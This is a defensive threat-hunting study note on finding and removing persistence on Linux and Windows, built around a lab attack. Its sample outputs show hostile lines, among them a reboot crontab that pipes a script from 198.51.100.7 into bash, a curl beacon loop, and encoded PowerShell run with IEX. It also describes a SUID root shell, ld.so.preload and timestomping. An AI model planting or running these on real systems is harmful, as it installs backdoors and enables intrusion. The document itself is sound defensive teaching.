---
title: "Hunting Persistence on Linux & Windows"
parent: "[[S07 - Endpoint Detection & Threat Hunting]]"
order: 2
status: sub-node
difficulty: hard
aliases:
  - "persistence hunting"
  - "osquery"
  - "autoruns"
  - "WMI event subscription"
  - "ld.so.preload"
tags: [security, persistence, osquery, threat-hunting, linux, windows]
category: Security Roadmap
verified: 2026-12-22
---

# Hunting Persistence on Linux & Windows

**Parent:** [[S07 - Endpoint Detection & Threat Hunting]] | **Track:** [[Security Roadmap]]

> [!info] Sub-Node
> Attackers rarely get in twice the same way, so the first thing they do is make sure they can come back: a service, a scheduled job, a key, an account. Persistence is also their weak point. It has to be written somewhere the system reads at boot or logon, and there are only so many such places. Know the places, know what normally lives there, and you find the attacker.

> [!abstract] What you will be able to do after this note
> - List the common persistence places on Linux and Windows and the ATT&CK techniques they map to
> - Hunt each place with osquery, and with Windows event logs and Sysmon
> - Compare a system against a known-good baseline and read the difference
> - Use file integrity monitoring, and know what it misses
> - Remove persistence in an order that does not tip off the attacker

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **CompTIA CySA+ (CS0-003)** | 1.x Indicators of malicious activity on hosts, 2.x analysis |
> | **Blue Team Level 1** | Digital forensics and incident response: persistence |
> | **GIAC GCIH** | Persistence and post-exploitation |

---

## 1. Where Persistence Lives

> [!model] Mental model: everything that runs by itself was written down somewhere
> Nothing starts on its own. Every program that runs at boot, on a schedule or at logon is listed in a file, a registry key or a database that the system reads. The attacker has to add a line to one of those lists. Hunting persistence is reading every list and asking of every line: who put this here, and when?

| Place | Linux | Windows | ATT&CK |
| :--- | :--- | :--- | :--- |
| Services | systemd units in `/etc/systemd/system`, `~/.config/systemd/user` | Services (`HKLM\...\Services`) | T1543 |
| Schedules | cron (`/etc/crontab`, `/etc/cron.d`, user crontabs), systemd timers, `at` | Scheduled tasks | T1053 |
| Logon and shell start | `/etc/profile.d`, `~/.bashrc`, `~/.profile` | Run and RunOnce keys, Startup folder, Winlogon values | T1546, T1547 |
| Remote access | `~/.ssh/authorized_keys` | Remote Desktop, added accounts | T1098 |
| Accounts | New users, a second UID 0, sudoers entries | New local or domain accounts, group changes | T1136 |
| Loading code into other programs | `/etc/ld.so.preload`, `LD_PRELOAD`, PAM modules, kernel modules | DLL search order, COM hijacking, AppInit, IFEO debuggers | T1574 |
| Event triggered | udev rules, git hooks | WMI event subscriptions | T1546 |
| Backdoored binaries | SUID shells, replaced `sshd` | Replaced accessibility tools (`sethc.exe`) | T1548, T1554 |

Web shells (a script in the web root) and cloud persistence (access keys, OAuth apps, mailbox rules) are just as common in real incidents; S09 covers them.

**Practice:**
- [ ] For each Linux row, find one place on your own machine that is normally empty and one that normally holds entries
- [ ] Map each of the nine changes the lab attack makes (`attack/stage1.sh`) to a row of the table

---

## 2. Linux: the Lab's Nine Changes, One Place at a Time

> [!model] Mental model: a burglar who hides several spare keys
> One key under the mat, one with a neighbour, one cut for the back door. Finding one key and changing that lock is not enough: the others still work, and some of them put the first one back.

The attack in `attack/stage1.sh`, as root through alice's sudo rights:

1. **systemd service** `networkd-dispatcher-helper.service`: a name close to a real Ubuntu service, `Restart=always`, starts the implant at boot. Hunt: `./hunt.sh 03` lists enabled units in `/etc/systemd/system`, which packages do not use (they install to `/usr/lib/systemd/system`).
2. **Two cron entries**: `/etc/cron.d/apt-compat-check` restarts the implant every 10 minutes if it is not running, and alice's own crontab runs `curl ... | bash` at reboot. The second survives even if every root change is removed. Hunt: `./hunt.sh 04`.
3. **An SSH key** for root, with the comment `ansible@deploy01` to look like automation. Hunt: `./hunt.sh 05`. Ask who owns every key; a key with no owner is removed.
4. **A second UID 0 account**, `systemd-netd`, with a password. The kernel checks the number, not the name: any UID 0 account is root. Hunt: `./hunt.sh 06`.
5. **`/etc/ld.so.preload`**: every dynamically linked program now loads `libnss_cache.so.2` first. The lab's library only records that it ran; a real rootkit library hides files, processes and connections from `ls`, `ps` and `ss`. The file should not exist on a normal system. Hunt: `./hunt.sh 07`, and check from a statically linked tool or from outside the machine, because a rootkit can hide itself from the tools you use.
6. **A login script**, `/etc/profile.d/vte-fix.sh`: starts the implant whenever anyone logs in with a login shell. Hunt: `./hunt.sh 10`.
7. **A SUID copy of bash** in a hidden directory: anyone who runs `.dbus-session -p` gets a root shell. osquery's `suid_bin` table only checks the standard program directories, so hunt 08 walks the writable ones itself. Hunt: `./hunt.sh 08`.
8. **The running implant**, renamed `[kworker/u8:3-events]`, and a second process whose file was deleted after it started. Neither survives a reboot by itself; the service and cron bring the first back. Hunts 01 and 02.
9. **Anti-forensics**: alice's shell history deleted and linked to `/dev/null`, and the file times of the implant, unit and cron file copied from `/usr/bin/ls` with `touch -r`.

Timestomping changes the modification time (`mtime`), but the kernel sets the change time (`ctime`) itself whenever a file's metadata changes, and `touch` cannot set it. A file that claims to be from August but has a `ctime` from tonight was touched tonight. Hunts 09 and 10 print both.

**Practice:**
- [ ] Run all hunts with `./hunt.sh` and find each of the nine changes; note which hunt found which
- [ ] On web01, run `stat /var/tmp/.font-unix/kworkerd` and compare `Modify` with `Change`
- [ ] Explain why the systemd-netd account also appears in the `authorized_keys` hunt (hint: its home directory)

---

## 3. Windows: Services, Tasks, Run Keys and WMI

> [!model] Mental model: the same lists, in different drawers
> Windows has the same kinds of lists as Linux, kept in the registry, the task scheduler and the WMI repository instead of text files. The events that record a new entry are what you hunt in a SIEM.

The events to know:

| Persistence | Event that records it |
| :--- | :--- |
| Service installed | System 7045, Security 4697, Sysmon 13 on `...\Services\NAME\ImagePath` |
| Scheduled task created | Security 4698 (with the task XML), Task Scheduler Operational 106 |
| Run key, Winlogon, IFEO | Sysmon 12 and 13 (registry key and value) |
| WMI event subscription | Sysmon 19 (filter), 20 (consumer), 21 (binding); WMI-Activity Operational 5861 |
| Account created or added to a group | Security 4720, 4728, 4732 |

`./win-hunt.py persist` lists them from the S05 recordings (run `../siem/get-data.sh` first):

- **Service** `Updater` on WORKSTATION6, whose program is `%COMSPEC% /C start /b ... powershell -enc ...`: a service running a shell running encoded PowerShell, the PsExec-style lateral movement you triaged in S06.
- **Scheduled task** `\MordorSchtask` on WORKSTATION5, created by pgustavo, runs daily at 09:00. Its action is PowerShell that reads Base64 from the registry value `HKCU\Software\Microsoft\Windows\CurrentVersion\debug` and runs it. The payload is not in a file: a separate Sysmon 13 event shows PowerShell writing that value two seconds earlier.
- **WMI subscription** named `Updater`: a filter that fires when the system has been up for 4 to 5 minutes (so once after every boot), a command-line consumer running encoded PowerShell, and the binding that joins them. WMI persistence leaves no file and no Run key, and few administrators ever look in the WMI repository.

One trap: event IDs are only unique within one source. In the same recordings, Kernel-Boot also writes an event 20 and Terminal Services an event 21. The first version of `win-hunt.py` reported them as WMI events; it now checks the channel as well as the number. Do the same in every SIEM query.

On a live machine, Sysinternals **Autoruns** lists every autostart place in one view, with signatures and VirusTotal lookups, and `autorunsc -a * -c -h -s` gives the same as CSV for comparison across machines. Velociraptor has Windows artifacts for each place (next notes).

**Practice:**
- [ ] Run `./win-hunt.py persist` and decode one PowerShell payload with S06's `decode_ps.py`
- [ ] The run key `WindowsDefender` written by `MsMpEng.exe` also appears: explain why it is benign, using the program path and the process that wrote it

---

## 4. Baselines and Differences

> [!model] Mental model: spot the difference
> Two pictures of the same room, a month apart. You do not need to know what every object is; you only need to look at what changed. A baseline turns "is anything wrong on this machine?" into "what is new since it was known good?".

`./snapshot.sh NAME` saves the persistence inventory (units, cron, keys, accounts, SUID files, listening ports, login and preload files with hashes) as JSON. `up.sh` takes `baseline` on the fresh machine; after the attack, `./snapshot.sh after` and `diff.py` show exactly nine differences, and nothing else.

Making this work in real life:

- Take baselines from the build (the golden image or configuration management), not from a machine that may already be compromised.
- Expect legitimate change: packages, deployments, new staff. A diff is a list of questions, not of findings. Configuration management (Ansible, Puppet) is itself a baseline: anything it did not put there is suspect.
- Compare across machines as well as across time: ten web servers should have the same units. The one that differs is interesting (stacking, next note).
- Hashes catch content changes that keep the same name and time.

**Practice:**
- [ ] Add a cron job of your own on web01 as a "legitimate change", take a new snapshot, and diff against `after`
- [ ] Extend `snapshot.sh` with one more table (for example `kernel_modules` or `sudoers`) and take a new baseline

---

## 5. File Integrity Monitoring

> [!model] Mental model: a motion sensor on the drawers
> A baseline tells you what is different now; file integrity monitoring (FIM) tells you when each drawer was opened and by what. It is only as good as the list of drawers you gave it.

The lab's osquery watches persistence places (`/etc`, cron and systemd directories, `.ssh` directories, `profile.d`, `sudoers.d`) and staging places (`/tmp`, `/var/tmp`, `/dev/shm`). `fim.py` prints one line per file with its actions in order and its hash.

Read the actions: `/etc/passwd` and `/etc/shadow` show `UPDATED > MOVED_TO`, the pattern of `useradd` writing a new copy and renaming it over the old one. `CREATED > UPDATED > ATTRIBUTES_MODIFIED > UPDATED` on the unit file is: created, written, times changed by `touch -r`.

What FIM misses, as the lab shows:

- `kworkerd` appears only as `ATTRIBUTES_MODIFIED > UPDATED`: its creation was missed because its directory was created a moment before and inotify had not started watching it yet.
- Directories you did not list. Watching everything is too noisy and too slow.
- Your own investigation: Velociraptor's temporary files and query files appear in the output. Note what you ran and when, so you can tell your traces from the attacker's.

Linux FIM in production: osquery, auditd watch rules (`-w /etc/ssh/sshd_config -p wa`), AIDE, Wazuh. Windows: Sysmon 11 (file create) with rules, and the EDR's own file events.

**Practice:**
- [ ] Run `python3 fim.py` and match each line to a step in `attack/stage1.sh`
- [ ] Write the auditd rule that would have recorded the process that wrote `/etc/ld.so.preload` (see [[Auditd]])

---

## 6. Removing Persistence

> [!model] Mental model: pull all the weeds at once
> If you pull one weed a day, the others keep spreading and the attacker notices the gardener. Map everything first, then remove it all in one go, then change the locks.

For web01, in order:

1. Isolate the host (or block 203.0.113.50 and 198.51.100.7) and collect evidence: memory, `ps`, connections, the sensor log, the files.
2. In one go: stop and disable the unit and delete it, delete `/etc/cron.d/apt-compat-check` and alice's crontab entry, the login script, `/etc/ld.so.preload` and the library, the SUID copy and the hidden directory, the extra account, the root SSH key; kill the remaining processes.
3. Change alice's password, remove her passwordless sudo, and rotate anything the attacker could read as root: SSH host keys, application secrets, certificates.
4. Snapshot and diff against the baseline again; hunt once more.
5. Decide whether to rebuild. Root access means you cannot fully trust the machine's own tools any more (`ld.so.preload` alone could have hidden things). If the server can be rebuilt from configuration management, rebuilding is safer and often faster.

**Practice:**
- [ ] Write the removal script for web01, run it, and confirm with a snapshot diff that no difference is left
- [ ] Reboot web01 (`docker restart web01`) and confirm that nothing comes back

---

## 7. What You Will Stumble Upon at Work

- **Legitimate services in `/etc/systemd/system`** written by vendors and admins, and cron jobs nobody remembers. Each one is a question for its owner.
- **Shared SSH keys** with no owner and no comment, copied across hundreds of servers. Key inventories are a common audit finding.
- **Monitoring agents with SUID helpers** or `ld.so.preload` entries (some profilers and security tools). Check the package that owns the file: `dpkg -S` or `rpm -qf`.
- **Group Policy and Intune** creating scheduled tasks and services on every Windows machine: a task on all machines is probably policy; a task on one machine is a lead.
- **Autoruns output with hundreds of entries**: filter to unsigned and non-Microsoft entries first.
- **"Just reimage it"**: correct for workstations, but find the entry point first, or the next image is compromised the same way.

---

## Read the Output

Real output from the lab. Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] `python3 diff.py out/baseline.json out/after.json` (part)
> ```text
> == crontab
>   + curl -s -m 5 http://198.51.100.7/s.sh | bash | @reboot |  |  | /var/spool/cron/crontabs/alice
>   + root pgrep -f "kworker/u8:3" >/dev/null || /var/tmp/.font-unix/kworkerd |  | * | */10 | /etc/cron.d/apt-compat-check
> == users
>   + 0 | /bin/bash | 0 | systemd-netd
> == suid_sgid_files
>   + 4755 | /var/tmp/.font-unix/.dbus-session | 1446024 | 0
> ```
> > [!note]- What it means
> > Four new entries since the baseline. alice's crontab downloads and runs a script at every reboot, independently of root. A system cron file restarts the implant every 10 minutes if no process matches its disguise. A new account with UID 0 and GID 0 is a second root. A SUID root file of 1,446,024 bytes, the size of `/bin/bash`, in a hidden directory under `/var/tmp` is a root shell for anyone who runs it with `-p`.

> [!output] `./hunt.sh 01`
> ```text
> +-----+--------+------+-------------------+-----------------------------------------------------------------------------------------------------------+---------+
> | pid | parent | name | path              | cmdline                                                                                                   | on_disk |
> +-----+--------+------+-------------------+-----------------------------------------------------------------------------------------------------------+---------+
> | 305 | 1      | bash | /usr/bin/bash     | [kworker/u8:3-events] -c while :; do curl -s -m 3 -o /dev/null http://203.0.113.50:8443/b; sleep 20; done | 1       |
> | 325 | 1      | .x   | /tmp/.ICE-unix/.x | [kworker/0:1H] 86400                                                                                      | 0       |
> +-----+--------+------+-------------------+-----------------------------------------------------------------------------------------------------------+---------+
> 
> ```
> > [!note]- What it means
> > Two processes whose command lines look like kernel threads but which run programs from disk: real kernel threads have an empty path. PID 305 is `bash` running a beacon loop. PID 325 runs `/tmp/.ICE-unix/.x`, and `on_disk 0` means that file no longer exists: it was deleted after it started. Its contents can still be recovered from `/proc/325/exe` until the process ends, so copy it before you kill it.

> [!output] `python3 fim.py` (part)
> ```text
> 23:38:59  persistence /etc/ld.so.preload                                                          CREATED > UPDATED                        0b046d6fe77f
> 23:38:59  persistence /etc/passwd                                                                 UPDATED > MOVED_TO                       644880efe33a
> 23:38:59  persistence /root/.ssh/authorized_keys                                                  CREATED > UPDATED                        6b9c956a810a
> 23:39:00  staging     /var/tmp/.font-unix/kworkerd                                                ATTRIBUTES_MODIFIED > UPDATED            852dbdb3ec8c
> ```
> > [!note]- What it means
> > All within a second: a preload file created, the account database rewritten (`useradd` writes a copy and renames it over `/etc/passwd`), and a new root `authorized_keys`, so root had no keys before. The implant shows no `CREATED`: its directory had just been made and was not watched yet, so the creation was missed and only the `touch -r` that changed its times was seen. The hash column lets you match files across machines.

> [!output] `./win-hunt.py persist` (part)
> ```text
> == Scheduled tasks created (Security 4698)
>   2020-09-21 07:15:47  WORKSTATION5   pgustavo    \MordorSchtask      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE...
> == WMI event subscriptions (Sysmon 19 filter, 20 consumer, 21 binding)
>   2020-09-04 20:43:26  WORKSTATION5   pgustavo    Updater             filter  SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_Per...
>   2020-09-04 20:43:27  WORKSTATION5   pgustavo    Updater             consumer C:\windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -enc SQBGACgA...
> ```
> > [!note]- What it means
> > Two persistence mechanisms on WORKSTATION5. A scheduled task runs hidden, non-interactive PowerShell that decodes and executes (`IEX`) a Base64 string; the full task XML shows it reads the payload from a registry value. A WMI subscription pairs a filter (fires a few minutes after boot) with a consumer that runs encoded PowerShell. Neither leaves a script file on disk, and `-W hidden` keeps the window out of the user's sight.

---

## Self-Check Questions

> [!question]- 1. Why does every persistence mechanism leave a trace somewhere?
> Nothing runs by itself: it must be listed in a file, registry key or database the system reads at boot, logon or on a schedule.

> [!question]- 2. Why is a unit file in `/etc/systemd/system` more interesting than one in `/usr/lib/systemd/system`?
> Packages install to `/usr/lib`; `/etc/systemd/system` holds units written by admins, or attackers.

> [!question]- 3. Why is a second account with UID 0 a full root account?
> The kernel checks the user ID, not the name.

> [!question]- 4. What does `/etc/ld.so.preload` do, and why check it from outside?
> It makes every dynamically linked program load a library first; a rootkit library can hide itself from tools on the same machine.

> [!question]- 5. How do you spot a file whose modification time was faked with `touch -r`?
> Its change time (`ctime`) is recent, because the kernel sets it and `touch` cannot.

> [!question]- 6. Which events record a new Windows service, scheduled task and WMI subscription?
> 7045 (or 4697), 4698, and Sysmon 19, 20 and 21.

> [!question]- 7. Why must a Windows event query check the channel or provider, not just the ID?
> IDs are only unique within one source; other providers reuse the same numbers.

> [!question]- 8. What does a baseline diff give you, and what does it not?
> A list of what changed since a known-good point; it does not say which changes are malicious.

> [!question]- 9. Why did osquery's file monitoring miss the creation of `kworkerd`?
> Its directory was created just before, and the watch on the new directory was added too late.

> [!question]- 10. Why remove all persistence in one go, and what comes right after?
> Partial removal warns the attacker and lets the rest restore it; afterwards rotate every credential the attacker could have read.

---

## Quick Cheat Sheet

| Goal | Command or fact |
| :--- | :--- |
| All Linux hunts | `./hunt.sh` (or `./hunt.sh 06` for one) |
| Ad-hoc osquery | `docker exec -it web01 osqueryi` then `SELECT * FROM crontab;` |
| Baseline and diff | `./snapshot.sh NAME`, `python3 diff.py out/A.json out/B.json` |
| File changes | `python3 fim.py --since 23:30` |
| Windows persistence | `./win-hunt.py persist` |
| Faked times | compare `Modify` and `Change` in `stat FILE` |
| Recover a deleted running program | `cp /proc/PID/exe /root/evidence/` |
| Windows events | 7045, 4697 service; 4698 task; Sysmon 13 registry; Sysmon 19, 20, 21 WMI; 4720 account |

---

## Connections

- **Parent:** [[S07 - Endpoint Detection & Threat Hunting]]
- **Previous:** [[How EDR Works]]
- **Next:** [[Threat Hunting Method & Living off the Land]]
- **Related:** [[Creating New Services]], [[Cron Jobs]], [[SSH & Tunneling]], [[Auditd]], [[Windows Security Event Logs]], [[PowerShell & Sysmon Logging]]
